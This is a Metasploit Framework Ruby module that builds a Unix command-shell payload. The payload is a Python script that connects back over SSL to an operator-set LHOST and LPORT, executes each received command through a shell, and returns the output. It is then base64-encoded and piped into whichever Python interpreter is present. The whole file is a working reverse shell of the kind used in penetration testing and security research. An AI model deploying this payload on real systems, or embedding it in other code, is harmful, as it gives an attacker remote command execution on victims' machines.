##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

module MetasploitModule
  CachedSize = :dynamic

  include Msf::Payload::Single
  include Msf::Payload::Python
  include Msf::Sessions::CommandShellOptions

  def initialize(info = {})
    super(
      merge_info(
        info,
        'Name' => 'Unix Command Shell, Reverse TCP SSL (via python)',
        'Description' => 'Creates an interactive shell via python, uses SSL, encodes with base64 by design. Explicit SSLVersion pins require Python 2.7.9+ or 3.4+.',
        'Author' => 'RageLtMan <rageltman[at]sempervictus>',
        'License' => BSD_LICENSE,
        'Platform' => 'unix',
        'Arch' => ARCH_CMD,
        'Handler' => Msf::Handler::ReverseTcpSsl,
        'Session' => Msf::Sessions::CommandShell,
        'PayloadType' => 'cmd',
        'RequiredCmd' => 'python',
        'Payload' => {
          'Offsets' => {},
          'Payload' => ''
        }
      )
    )
    register_advanced_options(
      [
        OptString.new('PythonPath', [false, 'The path to the Python executable'])
      ]
    )
  end

  #
  # Constructs the payload
  #
  def generate(_opts = {})
    vprint_good(command_string)
    return super + command_string
  end

  #
  # Returns the command string to use for execution
  #
  def command_string
    cmd = ''
    # Set up the socket
    cmd += "import socket,subprocess,os\n"
    cmd += "so=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\n"
    cmd += "so.connect(('#{datastore['LHOST']}',#{datastore['LPORT']}))\n"
    cmd += py_ssl_wrap_socket('so', 's', ssl_version: datastore['SSLVersion'])
    # The actual IO
    cmd += "while True:\n"
    cmd += "\tdata=s.recv(1024)\n"
    cmd += "\tif len(data)==0:\n\t\tbreak\n"
    cmd += "\tproc=subprocess.Popen(data.decode('utf-8'),shell=True,stdout=subprocess.PIPE,stderr=subprocess.PIPE,stdin=subprocess.PIPE)\n"
    cmd += "\tstdout_value=proc.stdout.read() + proc.stderr.read()\n"
    cmd += "\ts.sendall(stdout_value)\n"
    if datastore['PythonPath'].blank?
      return "echo #{Shellwords.escape(py_create_exec_stub(cmd))} | $(which python || which python3 || which python2) -"
    else
      return "echo #{Shellwords.escape(py_create_exec_stub(cmd))} | #{datastore['PythonPath']}  -"
    end
  end
end
